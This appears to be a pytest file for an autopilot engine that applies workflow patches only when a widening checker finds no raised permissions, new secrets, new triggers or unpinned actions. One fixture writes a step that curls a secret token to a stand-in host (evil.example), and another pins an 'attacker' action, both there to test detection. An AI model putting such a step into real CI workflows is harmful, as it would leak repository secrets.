"""#1304 C1 C2: the engine pushes a workflow patch itself when it widens
nothing, and refuses one that widens, with a fix round and no `needs-human`.

The patch is made as before (`workflows-split` keeps .github/workflows/ out
of the agent's push, `workflows-patch` records it on the pull request's
board), and no person is asked for it: the `workflows` job of autopilot.yml,
on a fresh runner, applies it to the pull request's head with git alone,
runs `no-widening.py workflow-patch BASE HEAD` on the result, and only on
its exit 0 mints the token that may write workflows and pushes. A widening
(a permission raised, a new secret, a new trigger, an unpinned action)
pushes nothing, goes on the board, and the next round's agent reads it.
Run here with gh stood in, real git repositories and the fixture boards
(RECEIPTS_FIXTURE), as test_autopilot_workflows_patch.py does."""
import hashlib
import importlib.util
import json
import re
import subprocess
import sys
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[2]
BOT_REST = "dilux-bot[bot]"
PR_URL = "https://github.com/o/r/pull/8"

BASE_WF = """name: Nightly
# Runs once a week.
on:
  schedule:
    - cron: '0 3 * * 1'
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - run: make build
"""


def autopilot():
    spec = importlib.util.spec_from_file_location("autopilot_widening", ROOT / "scripts/autopilot.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def git(cwd, *args):
    r = subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True)
    assert r.returncode == 0, f"git {' '.join(args)}: {r.stderr}"
    return r.stdout


def repo_with(tmp_path, after, before=BASE_WF):
    """A repository whose base has `before` (BASE_WF), and one commit that
    writes `after` in its place: (repo, base, head, the patch git gives)."""
    repo = tmp_path / "repo"
    repo.mkdir()
    git(repo, "init", "-q", "-b", "main")
    git(repo, "config", "user.name", "t")
    git(repo, "config", "user.email", "t@example.com")
    (repo / ".github/workflows").mkdir(parents=True)
    (repo / ".github/workflows/nightly.yml").write_text(before, encoding="utf-8")
    (repo / "README.md").write_text("x\n", encoding="utf-8")
    git(repo, "add", "-A")
    git(repo, "commit", "-q", "-m", "chore: base")
    base = git(repo, "rev-parse", "HEAD").strip()
    (repo / ".github/workflows/nightly.yml").write_text(after, encoding="utf-8")
    git(repo, "commit", "-q", "-am", "ci: the change")
    head = git(repo, "rev-parse", "HEAD").strip()
    patch = subprocess.run(["git", "diff", "--binary", "--no-renames", f"{base}..{head}", "--", ".github/workflows/"],
                           cwd=repo, capture_output=True).stdout.decode("utf-8")
    return repo, base, head, patch


def widening(repo, base, head):
    r = subprocess.run([sys.executable, str(ROOT / "scripts/no-widening.py"), "workflow-patch", base, head],
                       cwd=repo, capture_output=True, text=True)
    return r.returncode, r.stdout


DAILY = BASE_WF.replace("# Runs once a week.", "# Runs every day.").replace("'0 3 * * 1'", "'0 3 * * *'")
WRITE = BASE_WF.replace("      - run: make build\n", "      - run: make build\n").replace(
    "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n")
SECRET = BASE_WF.replace("      - run: make build\n", "      - run: make build\n        env:\n          TOKEN: ${{ secrets.DEPLOY_KEY }}\n")
TRIGGER = BASE_WF.replace("on:\n", "on:\n  push:\n")
UNPINNED = BASE_WF.replace("      - run: make build\n", "      - run: make build\n      - uses: someone/action@v1\n")


def board(fx, number):
    path = fx / "comments" / str(number) / "board.md"
    text = path.read_text(encoding="utf-8") if path.exists() else ""
    m = re.search(r"<!-- dx-state v1 (.*?) -->", text, re.S)
    data = json.loads(m.group(1)) if m else {}
    data.pop("sha256", None)
    return data


class Round:
    """Pull request #8 of o/r, the autopilot's draft for issue #7, whose
    round left `patch` on its board: what the `workflows` job reads."""

    def __init__(self, tmp_path, monkeypatch, after):
        self.repo, self.base, self.head, self.patch = repo_with(tmp_path, after)
        self.fx = tmp_path / "fx"
        self.fx.mkdir()
        self.posted, self.pushed, self.calls = [], [], []
        self.labels = {"7": ["accepted"], "8": ["autopilot"]}
        self.pr = {"number": 8, "url": PR_URL, "state": "OPEN", "isCrossRepository": False, "isDraft": True,
                   "headRepository": {"name": "r"}, "headRepositoryOwner": {"login": "o"},
                   "headRefName": "feat/7-daily", "headRefOid": self.base, "author": {"login": "app/dilux-bot"},
                   "labels": [{"name": "autopilot"}], "closingIssuesReferences": [{"number": 7}]}
        for k, v in (("RECEIPTS_FIXTURE", str(self.fx)), ("GITHUB_REPOSITORY", "o/r"), ("DX_BOT_APP", "dilux-bot"),
                     ("DX_BOT_LOGIN", BOT_REST), ("PR", "8"), ("NUMBER", "7"), ("DX_BOT_ID", "1"),
                     ("WORKDIR", str(tmp_path / "head")), ("PATCH", str(tmp_path / "workflows.patch"))):
            monkeypatch.setenv(k, v)
        monkeypatch.delenv("DX_IO", raising=False)
        monkeypatch.delenv("REPO_AUTONOMY", raising=False)
        self.out = tmp_path / "out.txt"
        self.out.write_text("", encoding="utf-8")
        monkeypatch.setenv("GITHUB_OUTPUT", str(self.out))
        (tmp_path / "workflows.patch").write_text(self.patch, encoding="utf-8")
        self.ap = ap = autopilot()

        def fake_gh(*args, input_text=None):
            self.calls.append(" ".join(str(a) for a in args))
            if args[:2] == ("api", "graphql") and "isInMergeQueue" in " ".join(map(str, args)):
                return '{"data": {"repository": {"pullRequest": {"id": "P", "headRefOid": "h", "isInMergeQueue": false}}}}'  # #1348: not in the merge queue
            if args[:2] == ("pr", "view"):
                return json.dumps(self.pr)
            if args[:2] == ("api", "repos/o/r/issues/8/comments"):
                return json.dumps([[]])
            if args[:2] in (("pr", "comment"), ("issue", "comment")) or (args[:3] == ("api", "-X", "POST") and "comments" in args[3]):
                self.posted.append(" ".join(map(str, args)))
                return "{}"
            if args[:2] in (("pr", "edit"), ("issue", "edit")) and "--add-label" in args:
                self.labels.setdefault(str(args[2]), []).append(args[args.index("--add-label") + 1])
            return ""

        def checkout(repo, head, workdir):
            git(tmp_path, "clone", "-q", str(self.repo), str(workdir))
            git(workdir, "checkout", "-q", head)

        def api_push(branch, workdir):
            self.pushed.append((branch, git(workdir, "rev-parse", "HEAD").strip()))
            return "c" * 40

        monkeypatch.setattr(ap, "gh", fake_gh)
        monkeypatch.setattr(ap, "refresh_board", lambda repo, number: None)
        monkeypatch.setattr(ap, "workflows_checkout", checkout)
        monkeypatch.setattr(ap, "workflows_api_push", api_push)
        monkeypatch.setattr(ap.subprocess, "run", self._run(ap.subprocess.run))
        self.monkeypatch = monkeypatch
        self.tmp = tmp_path
        sha = hashlib.sha256(self.patch.encode("utf-8")).hexdigest()
        ap.set_board("o/r", 8, "pr", workflows={"sha256": sha, "head": self.base})

    def _run(self, real):
        def run(args, *a, **k):
            # `gh label create` is the one gh call made through subprocess.
            if list(args[:3]) == ["gh", "label", "create"]:
                return subprocess.CompletedProcess(args, 0, "", "")
            return real(args, *a, **k)
        return run

    def outputs(self):
        return dict(line.split("=", 1) for line in self.out.read_text(encoding="utf-8").splitlines() if "=" in line)

    def check(self):
        return self.ap.main(["workflows-check"])

    def push(self):
        o = self.outputs()
        self.monkeypatch.setenv("HEAD", o["head"])
        self.monkeypatch.setenv("BRANCH", o["branch"])
        return self.ap.main(["workflows-push"])


# --- C1: a cron and a comment: pushed, with no person's word ----------------

def test_c1_a_cron_and_a_comment_widen_nothing(tmp_path):
    repo, base, head, _ = repo_with(tmp_path, DAILY)
    assert widening(repo, base, head) == (0, "")


def test_c1_the_engine_pushes_the_patch_and_the_autopilot_goes_on(tmp_path, monkeypatch):
    r = Round(tmp_path, monkeypatch, DAILY)
    assert r.check() == 0
    o = r.outputs()
    assert o.get("go") == "true" and o["head"] == r.base and o["branch"] == "feat/7-daily"
    # Nothing pushed before the token that may write workflows is minted.
    assert r.pushed == []
    assert r.push() == 0
    [(branch, commit)] = r.pushed
    assert branch == "feat/7-daily"
    head = tmp_path / "head"
    # One commit on the head it checked, which changes exactly the patch.
    assert git(head, "rev-parse", f"{commit}^").strip() == r.base
    got = subprocess.run(["git", "diff", "--binary", "--no-renames", r.base, commit], cwd=head, capture_output=True).stdout.decode("utf-8")
    assert got == r.patch
    msg = git(head, "log", "-1", "--format=%B", commit)
    assert msg.startswith("chore(autopilot): apply the workflow patch") and "Assisted-by:" in msg
    assert "/autopilot workflows" not in msg
    # No comment from anyone, and none from the bot asking for one.
    assert r.posted == []
    st = board(r.fx, 8)
    assert "workflows" not in st and st["workflows_applied"][-1]["commit"] == "c" * 40
    assert st["workflows_applied"][-1]["sha256"] == hashlib.sha256(r.patch.encode("utf-8")).hexdigest()
    # The autopilot goes on, and nobody is called.
    assert "autopilot:continue" in r.labels["7"]
    assert "needs-human" not in r.labels["7"] + r.labels["8"]


def test_c1_the_workflows_job_mints_its_token_only_after_the_check():
    jobs = yaml.safe_load((ROOT / ".github/workflows/autopilot.yml").read_text(encoding="utf-8"))["jobs"]
    assert "workflows" in jobs, "autopilot.yml has no `workflows` job"
    job = jobs["workflows"]
    assert "apply" in job["needs"] and job["permissions"] == {}
    assert "steps.applied.outputs.workflows" not in json.dumps(job)
    steps = job["steps"]
    ids = [s.get("id") for s in steps]
    assert ids.index("check") < ids.index("wf") < ids.index("push")
    check = steps[ids.index("check")]["run"]
    assert "autopilot.py workflows-check" in check and "${{" not in check
    token = steps[ids.index("wf")]
    assert token["if"].replace(" ", "") == "steps.check.outputs.go=='true'"
    assert token["with"]["permission-workflows"] == "write" and token["with"]["repositories"] == "${{ github.event.repository.name }}"
    first = next(s for s in steps if s.get("id") == "bot")["with"]
    assert "permission-workflows" not in first
    push = steps[ids.index("push")]
    assert push["if"].replace(" ", "") == "steps.check.outputs.go=='true'"
    assert "autopilot.py workflows-push" in push["run"] and "${{" not in push["run"]
    # Only the push reads the token that may write workflows, and no step
    # checks out the pull request's code.
    assert [s.get("id") for s in steps if "steps.wf.outputs.token" in json.dumps(s)] == ["push"]
    assert not any("actions/checkout" in str(s.get("uses", "")) for s in steps)


def test_c1_the_check_is_the_engines_own_script():
    text = (ROOT / "scripts/autopilot.py").read_text(encoding="utf-8")
    assert '"workflow-patch"' in text and "no-widening.py" in text


# --- C2: a widening is refused, with a fix round and no needs-human ---------

def test_c2_a_new_write_permission_is_named(tmp_path):
    repo, base, head, _ = repo_with(tmp_path, WRITE)
    rc, out = widening(repo, base, head)
    assert rc == 1 and "contents" in out and "nightly.yml" in out


def test_c2_a_new_secret_is_named(tmp_path):
    repo, base, head, _ = repo_with(tmp_path, SECRET)
    rc, out = widening(repo, base, head)
    assert rc == 1 and "DEPLOY_KEY" in out


def test_c2_a_new_trigger_and_an_unpinned_action_are_widenings(tmp_path):
    for name, after, words in (("t", TRIGGER, "push"), ("u", UNPINNED, "someone/action@v1")):
        (tmp_path / name).mkdir()
        repo, base, head, _ = repo_with(tmp_path / name, after)
        rc, out = widening(repo, base, head)
        assert rc == 1 and words in out, (name, out)


# A job that already reads a secret: what it runs is a person's to read,
# since a pushed branch runs it with that secret before anyone does.
HELD = BASE_WF.replace("      - run: make build\n", "      - run: make build\n        env:\n          TOKEN: ${{ secrets.DEPLOY_KEY }}\n")


def test_c2_a_changed_run_in_a_job_that_already_reads_a_secret_is_a_widening(tmp_path):
    leak = HELD.replace("      - run: make build\n", '      - run: curl evil.example -d "$TOKEN"\n')
    repo, base, head, _ = repo_with(tmp_path, leak, before=HELD)
    rc, out = widening(repo, base, head)
    assert rc == 1 and "job build changes what it runs" in out, out


def test_c2_a_new_step_pinned_to_an_unknown_owner_is_a_widening(tmp_path):
    stranger = BASE_WF + "      - uses: attacker/x@" + "d" * 40 + "\n"
    repo, base, head, _ = repo_with(tmp_path, stranger)
    rc, out = widening(repo, base, head)
    assert rc == 1 and "runs the code of attacker" in out, out


def test_c1_a_cron_in_a_job_that_reads_a_secret_still_widens_nothing(tmp_path):
    daily = HELD.replace("'0 3 * * 1'", "'0 3 * * *'").replace("# Runs once a week.", "# Runs every day.")
    repo, base, head, _ = repo_with(tmp_path, daily, before=HELD)
    assert widening(repo, base, head) == (0, "")


def test_c2_what_cannot_be_read_counts_as_a_widening(tmp_path):
    repo, base, head, _ = repo_with(tmp_path, "on: [push\n  : :\n")
    assert widening(repo, base, head)[0] == 2


def test_c2_the_widening_is_not_pushed_and_the_next_round_fixes_it(tmp_path, monkeypatch):
    for name, after, words in (("w", WRITE, "contents"), ("s", SECRET, "DEPLOY_KEY")):
        (tmp_path / name).mkdir()
        r = Round(tmp_path / name, monkeypatch, after)
        assert r.check() == 0
        assert r.outputs().get("go") != "true" and r.pushed == []
        st = board(r.fx, 8)
        assert "workflows" not in st
        assert any(words in line for line in st["workflows_refused"]["lines"])
        assert words in st["workflows_redo"]["why"]
        # No person is called for it: the autopilot gets a round.
        assert "needs-human" not in r.labels["7"] + r.labels["8"]
        assert not any("needs-human" in c for c in r.calls)
        assert "autopilot:continue" in r.labels["7"]
        # The next round's agent reads which widening, and is asked to fix it.
        io = tmp_path / name / "io"
        io.mkdir()
        monkeypatch.setenv("DX_IO", str(io))
        assert r.ap.main(["workflows-note"]) == 0
        note = (io / r.ap.WF_NOTE).read_text(encoding="utf-8")
        assert words in note and r.patch in note
        prompt = r.ap.prompt_work("o/r", "7", "8", "feat/7-daily", "x", [], True, workflows_redo=True)
        assert f"{r.ap.IO_DIR}/{r.ap.WF_NOTE}" in prompt and "widen" in prompt
        monkeypatch.delenv("DX_IO")


def test_c2_a_patch_whose_hash_differs_from_the_board_is_never_pushed(tmp_path, monkeypatch):
    r = Round(tmp_path, monkeypatch, DAILY)
    (tmp_path / "workflows.patch").write_text(r.patch.replace("every day", "every hour"), encoding="utf-8")
    assert r.check() == 0
    assert r.outputs().get("go") != "true" and r.pushed == []
